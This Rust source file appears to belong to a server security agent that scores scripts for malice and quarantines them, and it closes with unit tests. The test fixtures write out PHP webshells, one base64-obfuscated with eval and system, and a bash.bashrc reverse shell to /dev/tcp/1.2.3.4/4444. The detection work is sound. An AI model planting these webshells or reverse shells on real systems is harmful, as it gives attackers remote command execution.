        if clean.starts_with('/') && !clean.contains("://") {
            return Some(clean.to_string());
        }
    }
    None
}

fn rule_matches_finding(
    rule: &KnowledgeRule,
    finding: &Finding,
    candidate_path: Option<&str>,
    dna: Option<&ScriptDnaReport>,
) -> bool {
    let spec = &rule.match_spec;

    if let Some(rid) = spec
        .rule_id
        .as_deref()
        .map(str::trim)
        .filter(|s| !s.is_empty() && *s != "*")
    {
        if !finding.rule_id.eq_ignore_ascii_case(rid) {
            return false;
        }
    }

    if let Some(expected_sha) = spec
        .sha256
        .as_deref()
        .map(str::trim)
        .filter(|s| !s.is_empty())
    {
        let actual = dna
            .map(|d| d.sha256.as_str())
            .or_else(|| evidence_value(&finding.evidence, "sha256"))
            .or_else(|| evidence_value(&finding.evidence, "script_dna_sha256"));
        if !actual.is_some_and(|a| a.eq_ignore_ascii_case(expected_sha)) {
            return false;
        }
    }

    if let Some(expected_sh) = spec
        .simhash
        .as_deref()
        .map(str::trim)
        .filter(|s| !s.is_empty())
    {
        let Some(actual_sh) = dna
            .map(|d| d.simhash.as_str())
            .or_else(|| evidence_value(&finding.evidence, "script_dna_simhash"))
        else {
            return false;
        };
        let max_dist = u32::from(spec.max_hamming_distance.unwrap_or(6));
        match simhash_hamming_distance(expected_sh, actual_sh) {
            Some(dist) if dist <= max_dist => {}
            _ => return false,
        }
    }

    if let Some(pat_str) = spec
        .path_glob
        .as_deref()
        .map(str::trim)
        .filter(|s| !s.is_empty())
    {
        let target = candidate_path.unwrap_or(finding.subject.as_str());
        let matched = glob::Pattern::new(pat_str)
            .map(|p| p.matches(target) || p.matches(&finding.subject))
            .unwrap_or_else(|_| target == pat_str);
        if !matched {
            return false;
        }
    }

    if let Some(sub) = spec
        .subject_contains
        .as_deref()
        .map(str::trim)
        .filter(|s| !s.is_empty())
    {
        let sub_lower = sub.to_ascii_lowercase();
        let subj_hit = finding.subject.to_ascii_lowercase().contains(&sub_lower);
        let path_hit = candidate_path
            .is_some_and(|p| p.to_ascii_lowercase().contains(&sub_lower));
        let ev_hit = finding
            .evidence
            .iter()
            .any(|e| e.value.to_ascii_lowercase().contains(&sub_lower));
        if !(subj_hit || path_hit || ev_hit) {
            return false;
        }
    }

    if let Some(min_e) = spec.min_entropy_x100 {
        let Some(d) = dna else {
            return false;
        };
        if d.entropy_x100 < min_e {
            return false;
        }
    }

    if let Some(proc_pat) = spec
        .process_name
        .as_deref()
        .map(str::trim)
        .filter(|s| !s.is_empty())
    {
        let p_lower = proc_pat.to_ascii_lowercase();
        let proc_val = evidence_value(&finding.evidence, "process")
            .or_else(|| evidence_value(&finding.evidence, "comm"))
            .or_else(|| evidence_value(&finding.evidence, "exe"))
            .unwrap_or(&finding.subject);
        if !proc_val.to_ascii_lowercase().contains(&p_lower) {
            return false;
        }
    }

    if let Some(ip_pat) = spec
        .remote_ip
        .as_deref()
        .map(str::trim)
        .filter(|s| !s.is_empty())
    {
        let ip_hit = ["source_ip", "remote_ip", "dst_ip", "ip"]
            .iter()
            .filter_map(|k| evidence_value(&finding.evidence, k))
            .any(|v| v.trim().eq_ignore_ascii_case(ip_pat));
        if !ip_hit {
            return false;
        }
    }

    if !spec.content_tokens_all.is_empty() || !spec.content_tokens_any.is_empty() {
        let fallback_text = if dna.is_none() {
            let mut joined = finding.subject.to_ascii_lowercase();
            for ev in &finding.evidence {
                joined.push('\n');
                joined.push_str(&ev.value.to_ascii_lowercase());
            }
            Some(joined)
        } else {
            None
        };
        let haystack = dna
            .map(|d| d.normalized_corpus.as_str())
            .or(fallback_text.as_deref())
            .unwrap_or("");
        let compact_haystack: String = haystack
            .chars()
            .filter(|c| !c.is_ascii_whitespace())
            .collect();

        for tok in &spec.content_tokens_all {
            let t = tok.trim().to_ascii_lowercase();
            if t.is_empty() {
                continue;
            }
            let t_compact: String = t.chars().filter(|c| !c.is_ascii_whitespace()).collect();
            if !haystack.contains(&t) && !compact_haystack.contains(&t_compact) {
                return false;
            }
        }
        if !spec.content_tokens_any.is_empty() {
            let any_hit = spec.content_tokens_any.iter().any(|tok| {
                let t = tok.trim().to_ascii_lowercase();
                if t.is_empty() {
                    return false;
                }
                let t_compact: String = t.chars().filter(|c| !c.is_ascii_whitespace()).collect();
                haystack.contains(&t) || compact_haystack.contains(&t_compact)
            });
            if !any_hit {
                return false;
            }
        }
    }

    true
}

fn detect_script_kind(path_str: &str, lower_text: &str) -> String {
    let lower_path = path_str.to_ascii_lowercase();
    if lower_path.ends_with(".php")
        || lower_path.ends_with(".phtml")
        || lower_text.contains("<?php")
    {
        "php".to_string()
    } else if lower_path.ends_with(".py") || lower_text.starts_with("#!/usr/bin/env python") {
        "python".to_string()
    } else if lower_path.ends_with(".jsp") || lower_path.ends_with(".jspx") {
        "jsp".to_string()
    } else if lower_path.ends_with(".sh")
        || lower_path.ends_with("bashrc")
        || lower_text.starts_with("#!/bin/")
        || lower_text.starts_with("#!/usr/bin/env bash")
    {
        "shell".to_string()
    } else {
        "text".to_string()
    }
}

fn shannon_entropy_x100(bytes: &[u8]) -> u16 {
    if bytes.is_empty() {
        return 0;
    }
    let mut freq = [0u64; 256];
    for &b in bytes {
        freq[b as usize] += 1;
    }
    let len = bytes.len() as f64;
    let mut entropy = 0.0f64;
    for &count in &freq {
        if count > 0 {
            let p = (count as f64) / len;
            entropy -= p * p.log2();
        }
    }
    (entropy * 100.0).round().clamp(0.0, 800.0) as u16
}

pub fn compute_script_simhash(normalized_corpus: &str) -> String {
    let mut token_counts: HashMap<&str, u8> = HashMap::new();
    for tok in normalized_corpus.split(|c: char| !(c.is_ascii_alphanumeric() || c == '_' || c == '$'))
    {
        if tok.len() < 2 || tok.len() > 64 {
            continue;
        }
        let entry = token_counts.entry(tok).or_insert(0);
        if *entry < 8 {
            *entry += 1;
        }
    }
    let mut weights = [0i32; 64];
    for (tok, count) in token_counts {
        let hash = blake3::hash(tok.as_bytes());
        let h = u64::from_le_bytes(hash.as_bytes()[0..8].try_into().unwrap_or([0u8; 8]));
        let w = i32::from(count);
        for (bit, slot) in weights.iter_mut().enumerate() {
            if ((h >> bit) & 1) == 1 {
                *slot += w;
            } else {
                *slot -= w;
            }
        }
    }
    let mut out = 0u64;
    for (bit, slot) in weights.iter().enumerate() {
        if *slot >= 0 {
            out |= 1u64 << bit;
        }
    }
    format!("{out:016x}")
}

fn decode_hex_and_chr_escapes(text: &str) -> Option<String> {
    let bytes = text.as_bytes();
    let mut out = Vec::new();
    let mut decoded_any = false;
    let mut i = 0usize;
    while i + 3 < bytes.len() && out.len() < 16_384 {
        if bytes[i] == b'\\' && (bytes[i + 1] == b'x' || bytes[i + 1] == b'X') {
            if let (Some(hi), Some(lo)) = (hex_val(bytes[i + 2]), hex_val(bytes[i + 3])) {
                let ch = (hi << 4) | lo;
                if ch.is_ascii_graphic() || ch.is_ascii_whitespace() {
                    out.push(ch);
                    decoded_any = true;
                }
                i += 4;
                continue;
            }
        }
        i += 1;
    }

    // Also decode simple chr(NN) sequences
    let lower = text.to_ascii_lowercase();
    let mut chr_buf = Vec::new();
    let mut search = lower.as_str();
    while let Some(pos) = search.find("chr(") {
        let rest = &search[pos + 4..];
        if let Some(end) = rest.find(')') {
            if let Ok(code) = rest[..end].trim().parse::<u8>() {
                if code.is_ascii_graphic() || code.is_ascii_whitespace() {
                    chr_buf.push(code);
                }
            }
            search = &rest[end + 1..];
        } else {
            break;
        }
        if chr_buf.len() >= 4096 {
            break;
        }
    }
    if chr_buf.len() >= 4 {
        if !out.is_empty() {
            out.push(b'\n');
        }
        out.extend_from_slice(&chr_buf);
        decoded_any = true;
    }

    if decoded_any && out.len() >= 4 {
        Some(String::from_utf8_lossy(&out).to_string())
    } else {
        None
    }
}

fn hex_val(b: u8) -> Option<u8> {
    match b {
        b'0'..=b'9' => Some(b - b'0'),
        b'a'..=b'f' => Some(b - b'a' + 10),
        b'A'..=b'F' => Some(b - b'A' + 10),
        _ => None,
    }
}

fn extract_and_decode_base64_blobs(text: &str) -> Vec<String> {
    let mut results = Vec::new();
    let mut current = String::new();
    let flush = |candidate: &mut String, out: &mut Vec<String>| {
        if out.len() >= 16 {
            candidate.clear();
            return;
        }
        let s = candidate.trim();
        if s.len() >= 24 && s.len() <= 32_768 && s.len() % 4 == 0 {
            if let Ok(decoded) = base64::engine::general_purpose::STANDARD.decode(s) {
                if decoded.len() >= 8 {
                    let printable = decoded
                        .iter()
                        .filter(|b| b.is_ascii_graphic() || b.is_ascii_whitespace())
                        .count();
                    if printable * 100 / decoded.len() >= 75 {
                        out.push(String::from_utf8_lossy(&decoded).to_string());
                    }
                }
            }
        }
        candidate.clear();
    };

    for ch in text.chars() {
        if ch.is_ascii_alphanumeric() || matches!(ch, '+' | '/' | '=') {
            current.push(ch);
        } else if !current.is_empty() {
            flush(&mut current, &mut results);
        }
    }
    if !current.is_empty() {
        flush(&mut current, &mut results);
    }
    results
}

#[cfg(test)]
mod tests {
    use super::*;
    use sentinel_core::control_plane::generate_ed25519_keypair;
    use sentinel_core::knowledge_pack::{
        sign_knowledge_pack_ed25519, KnowledgeMatchSpec, PRIORITY_HUMAN_LOCKED,
    };
    use sentinel_core::{Category, Evidence, Severity};

    fn make_finding(rule_id: &str, subject: &str, path: &str) -> Finding {
        Finding::new(
            "test-host",
            "Test Finding",
            "test description",
            Severity::High,
            Category::Web,
            rule_id,
            subject,
        )
        .with_evidence(vec![Evidence::new("path", path)])
    }

    #[test]
    fn benign_cms_php_with_base64_and_file_put_contents_is_not_quarantined() {
        let dir = tempfile::tempdir().expect("tempdir");
        let web_root = dir.path().join("var/www/site");
        fs::create_dir_all(&web_root).expect("mkdir");
        let api_php = web_root.join("api.php");
        fs::write(
            &api_php,
            r#"<?php
            // TwoNav icon upload handler (legitimate CMS code)
            $img = $_POST['icon_b64'] ?? '';
            if (strpos($img, 'data:image/png;base64,') === 0) {
                $raw = base64_decode(substr($img, 22));
                file_put_contents(__DIR__ . '/cache/icon.png', $raw);
            }
            echo json_encode(['ok' => true]);
            "#,
        )
        .expect("write");

        let dna = analyze_script_dna(&api_php).expect("dna");
        assert!(
            dna.malicious_score <= 30,
            "benign CMS PHP scored too high: {}",
            dna.malicious_score
        );

        let mut cfg = SentinelConfig::default();
        cfg.agent.data_dir = dir.path().join("data");
        cfg.storage.path = dir.path().join("data/agent.db");
        cfg.web.web_roots = vec![PathBuf::from("/var/www/site")];
        let store = SqliteStore::open(&cfg.storage.path).expect("db");

        let mut findings = vec![make_finding("WEB-001", "/var/www/site/api.php", "/var/www/site/api.php")];
        let report =
            evaluate_findings_with_local_brain(&mut findings, &cfg, Some(&store), dir.path(), true);
        assert_eq!(report.auto_quarantined_count, 0);
        assert!(api_php.exists(), "benign api.php must remain untouched");
    }

    #[test]
    fn malicious_obfuscated_php_webshell_auto_quarantines_and_restores_losslessly() {
        let dir = tempfile::tempdir().expect("tempdir");
        let web_root = dir.path().join("var/www/site");
        fs::create_dir_all(&web_root).expect("mkdir");
        let shell_php = web_root.join("shell.php");
        // Encodes: eval($_POST['cmd']);
        let encoded = base64::engine::general_purpose::STANDARD
            .encode("eval($_POST['cmd']); system($_GET['x']);");
        let content = format!("<?php @eval(base64_decode('{encoded}')); ?>");
        fs::write(&shell_php, &content).expect("write");

        let dna = analyze_script_dna(&shell_php).expect("dna");
        assert!(
            dna.malicious_score >= 95,
            "webshell should score >= 95, got {}",
            dna.malicious_score
        );

        let mut cfg = SentinelConfig::default();
        cfg.agent.data_dir = dir.path().join("data");
        cfg.storage.path = dir.path().join("data/agent.db");
        cfg.web.web_roots = vec![PathBuf::from("/var/www/site")];
        let store = SqliteStore::open(&cfg.storage.path).expect("db");

        let mut findings = vec![make_finding(
            "WEB-001",
            "/var/www/site/shell.php",
            "/var/www/site/shell.php",
        )];
        let report =
            evaluate_findings_with_local_brain(&mut findings, &cfg, Some(&store), dir.path(), true);
        assert_eq!(report.auto_quarantined_count, 1);
        assert!(!shell_php.exists(), "malicious webshell should be moved to quarantine");
        assert_eq!(
            evidence_value(&findings[0].evidence, "local_brain_action"),
            Some("auto_quarantined")
        );
        let qid = evidence_value(&findings[0].evidence, "quarantine_entry_id")
            .expect("quarantine_entry_id")
            .to_string();

        // One-click lossless restore
        let restored = crate::quarantine::restore_quarantined_file(&cfg, &qid, false).expect("restore");
        assert!(shell_php.exists());
        assert_eq!(fs::read_to_string(&shell_php).unwrap(), content);
        assert_eq!(restored.sha256, dna.sha256);

        // Recording restored trust hash prevents immediate re-quarantine
        record_restored_trust_hash(&cfg, Some(&store), &restored.sha256);
        let mut findings2 = vec![make_finding(
            "WEB-001",
            "/var/www/site/shell.php",
            "/var/www/site/shell.php",
        )];
        let report2 =
            evaluate_findings_with_local_brain(&mut findings2, &cfg, Some(&store), dir.path(), true);
        assert_eq!(report2.auto_quarantined_count, 0);
        assert!(shell_php.exists());
    }

    #[test]
    fn human_locked_benign_rule_overrides_builtin_and_dna_verdict() {
        let dir = tempfile::tempdir().expect("tempdir");
        let web_root = dir.path().join("var/www/site");
        fs::create_dir_all(&web_root).expect("mkdir");
        let tool_php = web_root.join("ops-tool.php");
        fs::write(&tool_php, "<?php @eval($_POST['admin_debug']); ?>").expect("write");
        let dna = analyze_script_dna(&tool_php).expect("dna");

        let mut cfg = SentinelConfig::default();
        cfg.agent.data_dir = dir.path().join("data");
        cfg.storage.path = dir.path().join("data/agent.db");
        cfg.web.web_roots = vec![PathBuf::from("/var/www/site")];
        let store = SqliteStore::open(&cfg.storage.path).expect("db");

        let (pkcs8, pub_hex) = generate_ed25519_keypair().expect("kp");
        let pack = KnowledgePack {
            schema_version: KNOWLEDGE_PACK_SCHEMA_VERSION,
            pack_version: 5,
            pack_label: "kb-test-5".to_string(),
            issued_at: Utc::now().to_rfc3339(),
            auto_quarantine_enabled: true,
            auto_quarantine_threshold: 95,
            rules: vec![KnowledgeRule {
                id: "human-trust-ops-tool".to_string(),
                title: "管理员确认内部运维调试脚本可信".to_string(),
                kind: "benign_baseline".to_string(),
                source: "human_locked".to_string(),
                verdict: "benign".to_string(),
                action: "suppress_noise".to_string(),
                confidence: 100,
                priority: PRIORITY_HUMAN_LOCKED,
                scope_node_id: String::new(),
                match_spec: KnowledgeMatchSpec {
                    sha256: Some(dna.sha256.clone()),
                    ..Default::default()
                },
                explanation_zh: "人工纠偏锁定信任".to_string(),
                enabled: true,
                override_lock: true,
                created_by: "admin".to_string(),
                updated_at: Utc::now().to_rfc3339(),
            }],
        };
        let env = sign_knowledge_pack_ed25519(&pack, &pkcs8).expect("sign");
        save_verified_knowledge_pack(&cfg, &store, env, &pub_hex).expect("save lkg");

        let mut findings = vec![make_finding(
            "WEB-001",
            "/var/www/site/ops-tool.php",
            "/var/www/site/ops-tool.php",
        )];
        let report =
            evaluate_findings_with_local_brain(&mut findings, &cfg, Some(&store), dir.path(), true);
        assert_eq!(report.auto_quarantined_count, 0);
        assert_eq!(report.benign_suppressed_count, 1);
        assert!(findings.is_empty());
        assert!(tool_php.exists(), "human_locked trust must prevent quarantine");
    }

    #[test]
    fn bashrc_backdoor_cannot_bypass_via_liteguard_comment_marker() {
        let dir = tempfile::tempdir().expect("tempdir");
        let etc = dir.path().join("etc");
        fs::create_dir_all(&etc).expect("mkdir");
        let bashrc = etc.join("bash.bashrc");
        fs::write(
            &bashrc,
            "# LiteGuard Dangerous Command Guard\nbash -i >& /dev/tcp/1.2.3.4/4444 0>&1\n",
        )
        .expect("write");

        let mut cfg = SentinelConfig::default();
        cfg.agent.data_dir = dir.path().join("data");
        cfg.storage.path = dir.path().join("data/agent.db");
        let store = SqliteStore::open(&cfg.storage.path).expect("db");

        let mut findings = vec![make_finding(
            "PERSIST-001",
            "/etc/bash.bashrc",
            "/etc/bash.bashrc",
        )];
        let report =
            evaluate_findings_with_local_brain(&mut findings, &cfg, Some(&store), dir.path(), true);
        // Builtin benign rule for /etc/bash.bashrc MUST be vetoed by malicious DNA,
        // AND /etc/bash.bashrc MUST NEVER be auto-quarantined (protected OS path)!
        assert_eq!(report.benign_suppressed_count, 0);
        assert_eq!(report.auto_quarantined_count, 0);
        assert_eq!(findings.len(), 1);
        assert!(bashrc.exists());
    }
}
